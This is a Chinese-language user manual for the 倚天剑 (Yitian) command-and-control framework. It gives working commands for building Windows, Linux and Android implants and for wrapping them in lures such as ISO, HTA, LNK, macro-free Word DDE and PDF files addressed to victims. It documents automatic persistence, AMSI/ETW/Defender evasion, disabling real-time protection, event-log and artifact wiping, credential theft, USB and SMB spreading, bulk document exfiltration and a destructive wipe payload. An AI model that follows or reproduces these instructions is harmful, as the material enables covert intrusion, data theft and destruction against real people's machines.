# 倚天剑 · 完整使用手册

> 当前版本：1.4.9 · [返回 README](../README.md) · [架构与分层](architecture.md) · [API v2](api-v2.md)

## 目录

- [第一部分 · 五分钟跑起来](#第一部分--五分钟跑起来)
- [第二部分 · 界面](#第二部分--界面)
- [第三部分 · 命令参考](#第三部分--命令参考)
- [第四部分 · 进阶用法](#第四部分--进阶用法)
- [第五部分 · 部署到服务器](#第五部分--部署到服务器)
- [第六部分 · 故障排查](#第六部分--故障排查)
- [第七部分 · 原理](#第七部分--原理)
- [第八部分 · 边界与注意事项](#第八部分--边界与注意事项)
- [附录 A · 配置文件全项](#附录-a--配置文件全项)
- [附录 B · 测试](#附录-b--测试)
- [附录 C · 环境依赖](#附录-c--环境依赖)
- [附录 D · 凭据与环境变量](#附录-d--凭据与环境变量)
- [附录 E · 基准与长稳](#附录-e--基准与长稳)

# 第一部分 · 五分钟跑起来

目标：在自己的机器上看到会话上线。

## 1.1 环境

| 项 | 要求 |
|---|---|
| 操作系统 | Windows 10/11（服务端与植入体都是；Linux 也能跑服务端） |
| Python | 3.8 以上。只用标准库，不需要 `pip install` 任何东西 |
| 浏览器 | Chrome / Edge / Firefox 任意 |

确认 Python 可用：

```powershell
python --version
# Python 3.12.14
```

> 本文所有命令都在项目根目录（含 `yitian\` 文件夹的那一层）执行。
> 换目录后先 `cd` 回来。

## 1.2 启动服务端

```powershell
cd <仓库根目录>
python -m yitian.server.cli serve --socks 1080
```

正常输出：

```
[*] 服务端公钥: a05ffa827d6b4fc3553a6a9ab32aed97e27b94a73e47638db46a2d1675c67a48
[*] 配置: C:\Users\你\.yitian\server.json
[*] 加密后端: cryptography(OpenSSL)   （没装 cryptography 时显示 pure-python）
[*] TCP  监听 0.0.0.0:8443
[*] HTTP 监听 0.0.0.0:8080
[*] API  http://127.0.0.1:5000
[*] 控制台 http://127.0.0.1:5000/console
[*] Token xx***xx（已脱敏；完整值读 C:\Users\你\.yitian\server.json 的 api_token）
[*] SOCKS5 127.0.0.1:1080
[*] 就绪，Ctrl+C 退出
```

这个窗口不要关。关掉服务端就停了。

1.0.2 起启动日志只打印脱敏后的 Token 与 SOCKS 密码——日志会落到
`/var/log/yitian.log`、被截图或贴进聊天，完整凭据不再进日志。完整值随时查
配置文件（`server.json` 的 `api_token`）：

```powershell
python -c "import json,os;print(json.load(open(os.path.expanduser('~/.yitian/server.json')))['api_token'])"
```

## 1.3 打开控制台

浏览器访问 `http://127.0.0.1:5000/console`（本地服务端），填密码或 Token，点「连接」。
两者都能登：密码先调 `/api/login` 换成 token 再用。

界面分三栏：

```
┌──────────┬─────────────────────────┬──────────────┐
│          │  终端 / 文件 / 任务 / 跳板  │              │
│  会话列表  │                         │  构建 / 投递   │
│          │                         │              │
└──────────┴─────────────────────────┴──────────────┘
   左：谁上线了      中：对选中的那台做什么      右：生成新载荷
```

## 1.4 生成第一个载荷

右侧「构建」页有三个预设，点第一个「快速上线」：

| 预设 | 连接方式 | 适合 |
|---|---|---|
| 快速上线 | 长连接（session），命令秒回 | 日常测试、自己盯着操作 |
| 免杀优先 | 90 秒轮询（beacon，±40% 抖动），外连频率低 | 真实环境，愿意用延迟换隐蔽 |
| 安卓 | APK，约 36 KB | Android 5.0+ |

> 两个 C# 预设的加壳、自动隐藏、自动持久化、全部对抗与反取证链都是默认开启，
> 运行即自动执行。选「免杀优先」不会让免杀能力变强，只是把外连频率从常驻换成
> 周期轮询，网络侧痕迹更少，代价是每条命令要等一个周期才回显。
> 要秒回就选「快速上线」。

需要确认的是「回连地址」：

- 载荷在本机跑 → 选 `127.0.0.1`（默认就是）
- 载荷在另一台机器跑 → 选本机的局域网 IP（如 `192.168.1.10`），
  否则那台机器会去连它自己，永远连不上

端口不用改。面板打开时从服务端 `/api/env` 读到实际监听值自动填好
（部署到服务器时是 `18443`，本地默认 `8443`）。若手动改成服务端没监听的端口，
点「生成」会弹窗警告：那种载荷能构建、能双击，但永远连不回来，
服务端一条连接日志都不会有。

点「生成」。产物落在 `C:\Users\你\.yitian\payloads\`。

## 1.5 让它上线

双击刚生成的 exe。几秒内左侧会话列表会多出一条，绿色 `alive`。

点它，中间「终端」页输入：

```
sysinfo
```

回车，会看到主机名、用户名、系统、IP。

> 没上线？见 [第六部分 · 故障排查](#第六部分--故障排查)。

---


# 第二部分 · 界面

## 2.1 左侧：会话列表

每条显示：会话 ID（16 位十六进制）、主机名、用户名、系统、传输类型、在线状态。

| 标记 | 含义 |
|---|---|
| `tcp` | 长连接。交互式操作与跳板走这条 |
| `http` | 轮询。每隔 sleep 秒来取一次任务，适合躲检测 |
| `https` | 加密轮询。同 http，但走 TLS |
| `dns` | DNS 隧道。只走 DNS 查询，最难被封 |
| `relay` | 通过另一个植入体中转进来的（P2P 子节点） |

会话 ID 是稳定的：同一份载荷、同一台机器，重连后 ID 不变，可以直接写进脚本。
同一份载荷投到不同机器上会各自生成不同 ID（按 `host_uid` 派生），
所以脚本里用主机名索引比用 ID 索引更耐改。

会话标题栏尾部有一小段 `hu:`，那是这台机器的 `host_uid` 前 8 位。
它同时是 `wipe` 令牌的来源（`WIPE-` + 这 8 位），每台机器不同。

## 2.2 中间 · 终端

输入框敲命令，回车执行。参数一律 `key=value`，多个参数用空格隔开。

```
shell cmd="ipconfig /all"
ls path=C:\Users
cat path=C:\Windows\win.ini
download path=C:\Users\Administrator\Desktop\报表.xlsx
```

完整命令表在第三部分。

## 2.3 中间 · 文件

双栏文件管理器：

- 顶部 `📡 目标机` 按钮：在「目标机目录」和「本机回收区」之间切换
- `↑` 上级目录，`⌂` 回到初始目录，路径框可直接输入跳转
- 点文件名下载；上传按钮把本机文件推上去

回收区是服务端 `~/.yitian/loot/` 目录，`download` / `grab` 回来的东西都在这里。

## 2.4 中间 · 任务

历史任务流水。每行一条：任务号、命令、状态、耗时。点一行看完整输出。

| 状态 | 含义 |
|---|---|
| `0` 待发 | 还没送出去（目标机在 sleep） |
| `1` 已发 | 送到目标机了，等结果 |
| `2` 完成 | 成功。数据库里成功存的是 2，不是 0 |
| `3` 失败 | 命令报错，输出里有原因 |

> 植入体上报 `status=0` 表示执行完毕，服务端落库时转成 2。所以成功一律看 2。

## 2.5 中间 · 跳板

跳板让目标机替你上网。

场景：目标机在公司内网，旁边有一台数据库服务器 `10.0.0.50`，只有内网能访问。

链路：浏览器 → 本机 SOCKS5 端口 → 加密送到目标机 → 目标机访问 `10.0.0.50`。

### 怎么用

服务端启动时带 `--socks 1080`（第 1.2 节已带）。

跳板页「① 选出口会话」，选一个 `tcp` 会话，点「钉住」。
不钉也行，不钉时自动用第一个存活的 TCP 会话。

「② 本机怎么用」点「测试链路」，返回 `ok: true` 即通。

让工具走这个代理：

```powershell
# curl 测内网网页
curl --socks5-hostname 127.0.0.1:1080 http://10.0.0.50/

# nmap 扫内网（必须 -sT，SYN 扫描不走代理）
proxychains4 nmap -sT -Pn 10.0.0.0/24

# SSH 进内网机器
ssh -o ProxyCommand="nc -X 5 -x 127.0.0.1:1080 %h %p" user@10.0.0.50
```

浏览器：

- Chrome / Edge：装 SwitchyOmega → 新建情景 → SOCKS5 → `127.0.0.1` 端口 `1080`
  → 勾选「使用 SOCKS v5 代理 DNS」（不勾会漏 DNS）
- Firefox：设置 → 网络设置 → 手动 → SOCKS 主机 `127.0.0.1` 端口 `1080`
  → 选 SOCKS v5 → 勾「使用 SOCKS v5 时代理 DNS 查询」

### 三个限制

1. 只有 TCP 能过。SOCKS5 CONNECT 只代理 TCP，UDP / ICMP 不走，
   `ping` 不通属正常。
2. 必须是 tcp 传输的会话。HTTP/DNS 是请求-响应模型，撑不起双向流。
3. 能看到什么取决于目标机的位置。目标机能访问的你就能访问，
   目标机进不去的你也进不去。

## 2.6 右侧 · 构建

预设按钮在上面，参数在下面。「高级选项」折叠着，点开才看到全部。

### 必填项

| 字段 | 说明 |
|---|---|
| 回连地址 | 载荷要去连谁。本机测试填 `127.0.0.1`，跨机器填局域网 IP |
| 文件名 | 载荷内部名，不带扩展名。建议随机 |

### 高级选项

语言 / 形态

| 选项 | 体积 | 目标机要求 | 什么时候选 |
|---|---|---|---|
| C# 原生 exe | 约 153 KB（裸 352 KB） | .NET Framework 4.0+ | Windows 目标，默认选它 |
| Linux 单文件 .py | 约 79 KB | python3（目标机需自带解释器） | Linux 目标 |
| Android APK | 约 36 KB | Android 5.0+ | 手机 |

上表是 **Windows `csc.exe` 参考构建**的实测体积（1.0.3 实测 157184 / 361472 /
81575 字节，APK 为历史实测 37260 字节）。控制台和 `/api/env` 的 `sizes` 字段读的是
**当前服务端最近一次真实构建**的字节数：Linux 服务器用 Mono/mcs 编译，同一份源码
通常差几 KB（线上实测约 156.5 / 366.5 / 73.7 KB），属于工具链差异，以控制台显示为准。
构建过什么形态就显示什么，没构建过的显示「未构建」——不再有手写死的数字。

端口由面板从服务端 `/api/env` 取实际监听值填好，不要手改。
若与服务端真实监听不一致，点「生成」会弹窗拦截：端口错的载荷能构建、能运行，
但 TCP 握手直接被 RST，服务端连一条连接日志都不会有。
（本地默认 `8443`，`tools/deploy_srv.py` 部署到服务器时是 `18443`。）

传输

| 传输 | 特点 | 什么时候用 |
|---|---|---|
| `tcp` | 长连接，实时，能做跳板 | 默认 |
| `http` | 每 N 秒轮询一次，混在正常网页流量里 | 目标有严格出网策略，只放 HTTP |
| `https` | 同上，但加密 | 同上，且能出 TLS |
| `dns` | 只发 DNS 查询 | 极端环境，只放 DNS。需要自己的域名 + NS 记录 |

模式

| 模式 | 行为 | 区别 |
|---|---|---|
| `session` | 一条长连接挂着，随时下发随时执行 | 响应快，但连接一直存在 |
| `beacon` | 睡 N 秒 → 醒来取任务 → 执行 → 睡 | 隐蔽，但有延迟 |

`sleep` 和 `jitter`：beacon 模式下睡多久、抖动百分比。
`sleep=60 jitter=30` 表示每 60 秒 ± 18 秒随机醒一次。
抖动用来打掉固定周期特征，不要设 0。

持久化方式

| 方式 | 权限要求 | 特点 |
|---|---|---|
| `auto` | 自动择优 | 默认。按权限从高到低试 |
| `run` | 普通用户 | 写 HKCU\Run，登录即启，最不容易被杀 |
| `run_hklm` | 管理员 | 写 HKLM\Run，所有用户生效 |
| `startup` | 普通用户 | 往启动目录扔快捷方式 |
| `schtask` | 普通用户 | 计划任务，可设触发条件 |
| `service` | 管理员 | 系统服务，最顽固，也最显眼 |

三个默认勾选的复选框（不用动）

- 加壳：AST 压缩 + lzma + ChaCha20 加密 + 多态 stub。产物无源码、每次哈希都不同
- 自动持久化：首次运行自己装自启动
- 自动隐藏：从 9 个 `%APPDATA%` 缓存类目录里随机挑一个落盘（目录名和文件名都随机），
  加隐藏+系统属性，然后拉起隐藏副本并退出原进程

反沙箱门禁（默认勾选，默认不拦截）

启动时检查：调试器、虚拟机、沙箱账号、分析工具、可疑父进程、计时加速。
命中项只写日志，照常上线。

默认不拦截的原因：装了 IDA、开着抓包工具、或跑在虚拟机里的正常机器也会命中，
拦了会表现为静默消失，跟被杀软杀掉一样，排查代价很高。

勾「命中后长休眠」才改为拦截：静默挂 6~7 小时，每分钟复查一次，
分析工具一关就放行，目的是熬过自动沙箱的报告超时。

上线即自动执行

> 下表是 C# 原生 exe 的动作。Linux 单文件 .py 只有首次驻留 + 常驻看护两条，
> 没有 ①②③④ 那一整套：Linux 侧没有 ntdll hook、PEB 伪装、AMSI Provider 这些
> Windows 专属对抗，对应位置换成了 ptrace 痕迹清理、/proc 自读检测绕过。
> 需要全套 Windows 对抗就选 C#。

| 阶段 | 内容 |
|---|---|
| ① 自保 | 去 ntdll hook、只允许微软签名 DLL、ETW 静音、提权、PEB 伪装成 `svchost.exe -k netsvcs`、拦 dump 工具、关 PowerShell 脚本块日志、注销 AMSI Provider |
| ② 驻留叠加 | HKCU Run + 启动目录副本 + WMI 永久事件订阅 + Active Setup + IFEO 粘滞键后门 + 缓存目录伪装副本 |
| ③ 杀软对策 | 枚举安全产品、自身加入 Defender 排除、关实时保护（需管理员） |
| ④ 反取证 | 清 Amcache / ShimCache / PSReadline / Prefetch / UserAssist / 最近文档 / 运行记录 / 事件日志 |
| ⑤ 常驻看护 | 每 2.5~3.5 分钟复查：启动项被清就补写、hook 被注回就重剥、实时保护被开就再关 |

Linux 单文件 .py 对应的行为

- 首次运行：按勾选完成一次驻留（自动隐藏 → 迁移到 `~/.cache` 下的伪装目录并
  改写 `~/.bashrc` / crontab；自动持久化 → 写自启动项），然后拉起隐藏副本退出原进程
- 常驻看护：每 2~3 分钟（随机，避免固定节律）核对一次登记的持久化点，
  被清掉就按原来那种手法补回去（原来写 crontab 就只补 crontab，
  不会把所有手法再铺一遍）；隐藏副本被隔离或删除，就从当前进程重新复制一份回去
- 不会重复安装：判据是持久化点是否真实存在，不是痕迹文件是否还在。
  台账被清理工具删掉不会导致重复安装（堆出多个启动项），台账残留也不会
  导致永不补装（重启即失联）

这些全自动，没有对应的手动命令。`selfdestruct` 时会再跑一遍 ④，然后才拆驻留、删自身。

### 复用于热更新与下载

- 高级策略里的「复用于热更新（同 build 身份）」下拉会列出 `/api/builds` 的历史构建。
  选中后，新包沿用同一 `build_id` / `build_token`，才能被同会话的一键更新接受；
  不选则生成全新身份，只适合首次上线。固定一行命令（现构建 `/b/<token>`）同样识别该设置：
  现构建出的包也沿用所选旧 build 的身份，不会退回新 build。
- 「生成后自动下载」默认关闭；下载不再删除服务器副本，产物保留在 `payloads/`
  供一键更新或再次下载。即使勾选自动下载，服务器副本也仍然保留。

## 2.7 右侧 · 投递

把载荷包成一个点开就执行的文件。19 种形态，按网关能拦什么来分组：

**容器型** —— 一个文件自带载荷，目标只需双击或解压

| 形态 | 原理 | 适用 |
|---|---|---|
| `iso` | 光盘镜像，Win10/11 双击挂载 | 绕过 Mark-of-the-Web，最稳 |
| `img` | 磁盘镜像，同 iso | 网关只拦 `.iso` 时换这个 |
| `zip` | 压缩包（lnk + 隐藏载荷 + 诱饵目录） | 任何 Windows 都能用 |

**解释器型** —— 系统自带宿主直接执行

| 形态 | 原理 | 适用 |
|---|---|---|
| `hta` | HTML Application，`mshta.exe` 解释 | 最通用，双击就执行 |
| `htm` | HTML 网页，内嵌浏览器打开触发 ActiveX | 伪装成帮助文件 |
| `vbs` | VBScript，`wscript` 执行 | 老系统兼容好 |
| `vbe` | VBScript 编码版 | 绕过只查 `.vbs` 的过滤 |
| `wsf` | Windows Script File，XML 分节 | 能塞更大载荷 |
| `js` | JScript，`wscript` 执行 | — |
| `jse` | JScript 编码版 | 绕过只查 `.js` 的过滤 |
| `bat` | 批处理，`certutil` 解码落盘 | 无脚本宿主限制时最直接 |
| `ps1` | PowerShell，`FromBase64String` 落盘 | 域内默认放行 |

**直接可执行型**

| 形态 | 原理 | 适用 |
|---|---|---|
| `scr` | 屏保程序（exe 改扩展名） | 伪装成屏保 |
| `lnk` | 快捷方式，指向载荷或 UNC | 体积最小，不触发 MOTW |

**文档 / 外壳型**

| 形态 | 原理 | 适用 |
|---|---|---|
| `docm` | Word + DDE 字段 | 打开即触发，绕宏安全设置 |
| `pdf` | PDF + OpenAction JavaScript | 阅读器弹窗触发 |
| `url` | Internet 快捷方式 | 指向 UNC 路径 |
| `scf` | Shell Command File | 资源管理器里直接执行 |
| `reg` | 注册表文件 | 导入即写启动项 |

用法：选形态 → 选载荷 → 填受害者看到的文件名 → 生成。

---


## 2.8 实时桌面

仅支持 **TCP/relay 会话 + 带 `desktop` 能力的新版 C# 载荷**。切到「桌面」标签会自动开流，
顶部可调帧率 / JPEG 质量 / 最大宽度；点击画面后可用鼠标、滚轮、键盘，输入框可发送中文文本。
「停止」断开流；切换会话或离开标签会自动关闭。

当前会话不支持时，「开始」按钮会被禁用并在悬停提示原因（HTTP/DNS 会话或旧载荷缺 `desktop`），
不会等到 API 返回 409 才发现。

## 2.9 PTY 终端

仅支持 **TCP/relay 会话 + `pty` 能力**（新版 C# / Python 载荷）。

1. 选 shell（`cmd` / `powershell` / `pwsh` / `bash`）→「打开 PTY」；
2. 输入框回车发送，输出经 WebSocket 实时回传；
3. 徽标显示流 ID 与目标主机；「关闭」、切换会话或离开标签都会关闭旧 PTY 并清屏。

与主「终端」的区别：主终端是逐条命令的任务模式（beacon 也能用、断线可排队）；
PTY 是真正的交互 shell，只支持长连接，会话切换时会强制关闭，避免把输入发到上一台机器。

## 2.10 分块传输

仅支持 **TCP/relay 会话 + `xfer` 能力**。两种方向：

- **下载到 loot**：填目标路径（可选保存名、`gzip`/`raw` 编码）→ 分块读取、逐块 CRC32、
  服务端整文件 SHA-256 校验后落入 `~/.yitian/loot/`；完成后可到「文件 → 本机回收区」下载到本机。
- **从 loot 上传**：左侧来源是 loot 中的文件名（先把本机文件上传到文件页的「本机回收区」），
  填目标路径、编码与限速 → 分块发送并等待远端 ACK，支持断点续传。

进度条显示字节进度、wire/raw 大小与编码；失败原因写在状态行。`POST /api/xfer/cancel` 可取消。

## 2.11 运维

进入运维页顶部会显示「当前目标：user@host [会话ID]」。切换会话会关闭旧 PTY、
清空配置/画像/更新状态并按需重载，不会把上一台机器的参数应用到新机器。

- **载荷热更新**：只有一个「一键更新」按钮。自动选包只接受与当前会话构建记录 **sha256 一致**的产物
  （构建记录需带 `meta.sha256`；优先 `meta.path`，丢失时在 `payloads/` 中按哈希查找），不再按名称或
  时间猜测其它 build 的包。找不到时返回 409，并提示用「复用于热更新」或 CLI `gen --reuse-build`
  重建同身份包。新包必须与目标会话同 `build_id`/`build_token`；否则载荷验签失败，阶段显示
  `校验失败 verify_failed`。阶段依次为：已下发 / 下载中 / 校验中 / 应用中 / 等待系统确认并重启 / 已完成。
  Android 需在手机上确认系统安装（华为可能还有纯净模式/滑块），载荷无法静默跳过。
- **运行时热配置**：先「读取当前配置」，确认目标会话后才可「应用热配置」；切换会话会清空旧值并要求重读。
  载荷缺 `hotcfg` 能力时按钮禁用并提示原因。支持 sleep / jitter；更细的 rhythm / endpoints 走 CLI 或 API。
- **环境画像与对抗建议**：风险徽标、评分（0–100）、平台、来源、置信度、tags、环境信号（findings）、
  建议动作（recommendations）、`ops_plan` / `persistence` 与原始 JSON。环境来自载荷上报；
  老载荷未上报时用会话元数据兜底并标为低置信度，建议重装新版载荷或下发 `profile` 补采。
- 所有按钮都按当前会话的 `caps` 与传输方式检查：不支持的按钮灰掉，悬停显示缺少的能力或限制原因。

---

# 第三部分 · 命令参考

## 3.1 植入体命令（控制台终端）

### 侦察

| 命令 | 参数 | 说明 |
|---|---|---|
| `sysinfo` | — | 主机名/用户/系统/架构/PID/IP/CPU，JSON 输出 |
| `ps` | — | 进程列表 |
| `env` | — | 全部环境变量 |
| `ls` | `path=` | 列目录 |
| `cat` | `path=` | 读文件（≤2 MB） |
| `download` | `path=` | 下载到服务端 loot 目录 |
| `grab` | `patterns=` `root=` `max_mb=` `depth=` | 按通配符批量打包成 zip 回传 |
| `screenshot` | — | 截屏（PNG，需目标机有 PIL） |

`grab` 最省事，举例：

```
grab patterns="*.docx;*.xlsx;*.pdf" root=C:\Users\Administrator\Documents max_mb=100
```

一条命令把文档目录里所有 Office 和 PDF 打包拉回来。

### 文件操作

| 命令 | 参数 | 说明 |
|---|---|---|
| `cd` | `path=` | 切换工作目录 |
| `mkdir` | `path=` | 建目录 |
| `rm` | `path=` | 删文件或目录 |
| `upload` | `path=` `data=` | 上传文件（控制台会自动 base64） |

### 命令执行

| 命令 | 参数 | 说明 |
|---|---|---|
| `shell` | `cmd="..."` `timeout=` | 执行系统命令，流式回传 |

引号规则：命令里有空格必须用双引号包住。

```
shell cmd="ipconfig /all"
shell cmd="net user"
shell cmd="wmic product get name,version" timeout=120
```

### 驻留与隐蔽

| 命令 | 参数 | 说明 |
|---|---|---|
| `persist` | `method=` | 手动装持久化。一般不用，默认已自动装 |
| `unpersist` | — | 按痕迹清单精确回滚所有持久化 |
| `hide` | `dir=` | 迁移到隐藏目录 + 加 hidden/system 属性 + 重装持久化 + 删原件 |
| `packinfo` | — | 查看加壳/构建/驻留信息，JSON |

`unpersist` 读 `~/.yj_persist.json` 痕迹清单逐条回滚，做过什么就撤什么。

### 传播

| 命令 | 参数 | 说明 |
|---|---|---|
| `spread` | `mode=lan` | 扫本机 /24 网段存活主机 + 开放端口 |
| `spread` | `mode=usb` | 启动 U 盘插入监控，插上就自动投放副本 |
| `spread` | `mode=smb host= user= pass=` | 凭据复用 + 远程计划任务 |

`usb` 模式是常驻的：命令返回后监控线程还在跑，之后每次插 U 盘都会自动投放。

### 控制

| 命令 | 参数 | 说明 |
|---|---|---|
| `sleep` | `sleep=` `jitter=` | 调整轮询间隔 |
| `kill` | — | 结束进程，保留持久化（下次开机还会起来） |
| `selfdestruct` | — | 自毁：清持久化 + 删自身与隐藏副本 + 退出 |
| `help` | `topic=` | 打印命令参考，可按主题过滤 |

`kill` 和 `selfdestruct` 的区别：

- `kill` 关掉当前进程。自启动还在，重启机器又活
- `selfdestruct` 彻底消失。反取证跑一遍、拆驻留、删自身和所有副本、然后退出

### wipe 令牌按机器算

`wipe` 是不可逆的破坏性载荷，所以要求一个确认令牌，令牌不对植入体直接拒绝。

1.0.1 起令牌是 `WIPE-` + **本机** `host_uid` 前 8 位，在会话标题栏的 `hu:`
后面就能看到。此前按 `build_id` 算，同一份载荷投到几台机器上令牌完全一样——
勾错了机器也照清，且没有第二次机会。

多选下发时控制台会逐台核对令牌，对不上的列出来二次确认。这些机器
最后会被植入体拒绝（不会误伤），但白跑一趟不如在下发前拦下来。

老载荷（1.0.0）没有 `host_uid`，令牌仍按 `build_id` 算，控制台跳过核对，
交给植入体自己判。

### 能力扩展

核心命令随载荷内置，其余能力靠运行时注入：

| 命令 | 参数 | 说明 |
|---|---|---|
| `packs` | — | 列出已加载的能力包 |
| `extend` | `action=list` | 同上 |
| `extend` | `action=load name=<包>` | 加载能力包，内存注入，不落盘 |
| `extend` | `action=unload name=<包>` | 卸载，命令从内存移除 |

7 个能力包：

| 包名 | 提供命令 | 内容 |
|---|---|---|
| `net` | `portscan` `arp` `netstat` `route` | 网络侦察 |
| `cred` | `wifi` `cmdkey` `browser` | WiFi 密码 / 凭据管理器 / 浏览器 Login Data |
| `av` | `av` `firewall` `defender` `exclude` | 杀软列表 / 防火墙 / Defender 排除项 |
| `ui` | `msgbox` `open` `wallpaper` | 弹窗 / 打开 URL / 换壁纸 |
| `spread` | `lan` `usb` `smb` | 横向传播 |
| `reg` | `regread` `regwrite` `regdel` | 注册表读写删 |
| `collect` | `collect` | 情报收集（主机/软件/自启动/服务/USB 历史/凭据线索） |

分包的原因：体积就是特征。核心能力全部内置在 153 KB 的壳里，
更大的能力按包下发、用完卸掉，不必让常驻样本一直背着全部代码。

## 3.2 服务端 CLI（PowerShell）

控制台能做的事 CLI 都能做，适合写脚本。

```powershell
# 看谁在线
python -m yitian.server.cli sessions

# 下发命令并等结果（-w）
python -m yitian.server.cli task <会话ID> shell cmd="whoami" -w

# 看某个任务的结果
python -m yitian.server.cli result 12

# 拉文件
python -m yitian.server.cli pull <会话ID> "C:\Users\Administrator\Desktop\报表.xlsx"

# 推文件
python -m yitian.server.cli push <会话ID> ".\本地工具.exe" "C:\Windows\Temp\t.exe"

# 批量打包拉回
python -m yitian.server.cli grab <会话ID> "*.docx;*.xlsx" -r "C:\Users" -m 200

# 一键情报收集（落盘 recon_*.json）
python -m yitian.server.cli collect <会话ID> -s all

# 看回收区
python -m yitian.server.cli loot

# 实时事件流
python -m yitian.server.cli watch

# 给会话注入能力包
python -m yitian.server.cli extend <会话ID> net -w

# 热更新（省略 payload 时自动选当前平台最新匹配包；新包需同 build 身份）
python -m yitian.server.cli update <会话ID>

# 构建时复用旧 build 身份（同 build_id/build_token，可被同会话热更新）
python -m yitian.server.cli gen --host 1.2.3.4 --reuse-build <旧 build_id 或名称> --name yj_v2

# 环境画像与对抗建议
python -m yitian.server.cli profile <会话ID>

# 运行时热配置：查看 / 修改 sleep 与 jitter
python -m yitian.server.cli config <会话ID>
python -m yitian.server.cli config <会话ID> --sleep 3 --jitter 10

# 分块传输：下载到 loot / 从 loot 上传到目标
python -m yitian.server.cli xfer get <会话ID> "C:\Users\a\报表.xlsx"
python -m yitian.server.cli xfer put <会话ID> "C:\Windows\Temp\tool.exe" tool.exe

# PTY 与实时桌面（REST 薄封装；桌面帧在控制台查看）
python -m yitian.server.cli term open <会话ID> --shell powershell
python -m yitian.server.cli desk open <会话ID> --fps 2 --quality 60 --width 1280
```

## 3.3 生成载荷（命令行方式）

### 先确认构建环境

三条轨道的依赖完全不同，缺了会编译失败。服务端本身不需要这些，
只有真的要生成对应载荷时才需要。

**C# 轨（`--lang cs`）**

| 需要 | 说明 |
|---|---|
| .NET Framework 4.0 编译器 | `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe`，Win10/11 自带 |
| nuget 引用程序集 | 跑 `python tools\install_refs.py` 下载一次，放在 `refs\` 下 |

> csc 只到 C# 5，没有 async/await、字符串插值、`nameof`。改 `yitian\server\cs\*.cs`
> 时注意语法，不然报一堆 CS 错误。

**Linux 轨（`--lang linux`）**

不需要任何构建工具，产出就是一个单文件 `.py`。目标机有 `python3` 就能跑。

**Android 轨（`--lang apk`）**

| 需要 | 说明 |
|---|---|
| Android SDK | 设 `ANDROID_HOME`，或放 `C:\yj_android\sdk`。**路径必须是纯 ASCII**——aapt2 不支持中文路径，`H:\工具\sdk` 这种会直接失败 |
| JDK 11+ | `javac` 要在 `PATH` 里 |
| 签名 keystore | 首次用 `keytool` 生成 `android.jks` 和 `android.jks.pass`（后者只存密码）。两个文件都不入库，各自准备 |

生成签名用的 keystore：

```powershell
keytool -genkeypair -v -keystore android.jks -alias yj -keyalg RSA `
        -keysize 2048 -validity 10000 -storepass 你的密码 -keypass 你的密码 `
        -dname "CN=System, OU=Update, O=Microsoft, L=Redmond, S=WA, C=US"
"你的密码" | Out-File -Encoding ascii android.jks.pass
```

### 生成

```powershell
# 最简：C# 原生 exe，默认全对抗
python -m yitian.server.cli gen --host 192.168.1.10 --port 8443 --lang cs --name yj_01

# Linux 单文件 .py（curl|python3 一行命令，需目标机有 python3）
python -m yitian.server.cli gen --host 192.168.1.10 --lang linux --name yj_lin

# 安卓
python -m yitian.server.cli gen --host 192.168.1.10 --lang apk --pkg com.android.update --label "系统更新"

# HTTP beacon，睡 60 秒抖动 30%
python -m yitian.server.cli gen --host 192.168.1.10 --transport http --mode beacon --sleep 60 --jitter 30

# DNS 隧道
python -m yitian.server.cli gen --host 192.168.1.10 --transport dns --dns-domain cdn.yourdomain.com
```

常用构建参数

| 参数 | 作用 |
|---|---|
| `--host` / `--port` | 回连地址与端口（必填） |
| `--lang cs\|linux\|apk` | 植入体语言 |
| `--transport tcp\|http\|https\|dns` | 传输方式 |
| `--mode session\|beacon` | 长连接 / 轮询 |
| `--sleep` / `--jitter` | beacon 间隔与抖动 |
| `--name` | 内部名（默认随机） |
| `--icon` | 自定义图标 `.ico` |
| `--console` | 保留控制台窗口（仅调试用） |
| `--relay-port` | 该载荷可作 P2P 父节点，监听此端口转发子节点 |
| `--persist-method` | 指定持久化方式，默认 `auto` |
| `--debug` | 植入体开调试输出 |

## 3.4 投递文件

```powershell
# HTA，自动现场编译一个 C# 载荷塞进去
python -m yitian.server.cli deliver --kind hta --host 192.168.1.10 --name-display "报销单明细"

# ISO（绕过 Mark-of-the-Web，Win10/11 双击挂载）
python -m yitian.server.cli deliver --kind iso --host 192.168.1.10 --vol DATA --decoy "资料"

# 用现成的 exe
python -m yitian.server.cli deliver --kind scr --exe ".\yj_01.exe" --name-display "屏幕保护程序"
```

---


# 第四部分 · 进阶用法

## 4.1 传输混用：同一台机器两份载荷

只用 tcp，网络一抖就掉线；只用 http，响应慢。

做法：同一台机器投两份载荷，传输不同、名字不同。

```powershell
python -m yitian.server.cli gen --host 1.2.3.4 --transport tcp  --mode session --name yj_t
python -m yitian.server.cli gen --host 1.2.3.4 --transport http --mode beacon --sleep 30 --jitter 40 --name yj_h
```

两份载荷的 `build_id` 不同，是两个独立会话，互不干扰。

- 主用 `tcp` 那条：实时操作、跳板、传文件
- `http` 那条当备份：tcp 断了它还在，30 秒后自己回来

同一份载荷投到多台机器上也没问题。1.0.1 起握手层带了 `host_uid`
（Windows 从 `MachineGuid` + 用户 SID、Linux 从 `/etc/machine-id`、
Android 从 `ANDROID_ID` 派生），服务端按它区分主机，
同一出口 IP 后面的几台机器各占一条会话，不会互相顶 `channel`；
TCP / HTTP / DNS 三条传输都生效。

一个传输一份载荷这条仍然成立：同一台机器上 tcp 和 http 两份载荷
`build_id` 不同，本来就是两个会话，不会串。

1.0.0 及更早的载荷没有 `host_uid`，同 NAT 多机仍会互顶。要修复效果
得重新生成载荷，见 [CHANGELOG.md](../CHANGELOG.md) 的升级说明。

## 4.2 P2P 中继：不暴露的服务端

team server 的公网 IP 一旦被标记，所有载荷全废。

做法：只让一台载荷直连 team server，其它载荷连它。

```powershell
# 父节点：带 relay 端口
python -m yitian.server.cli gen --host 1.2.3.4 --relay-port 9101 --name yj_parent
```

父节点上线后，服务端会记录它可作为中继。子节点生成时指定父节点：

```powershell
python -m yitian.server.cli gen --host 10.0.0.5 --port 9101 --name yj_child
```

子节点连的是父节点的内网 IP `10.0.0.5:9101`，不碰公网 team server。

效果：
- team server 只看到一个出口 IP
- 子节点和父节点之间是内网流量，不触发出网告警
- 父节点掉线，子节点自动重连到父节点的新地址（如果配了的话）

会话列表里子节点标 `relay`，`parent_id` 指向父节点。

## 4.3 能力包按需注入

常驻样本体积越小越安全，但核心命令又不能砍。

做法：基础命令编进壳里，扩展能力做成包，上线后按需注入。

```powershell
# 常规 C# 构建（内置全部命令）
python -m yitian.server.cli gen --host 1.2.3.4 --lang cs --name yj_slim

# 上线后按需注入
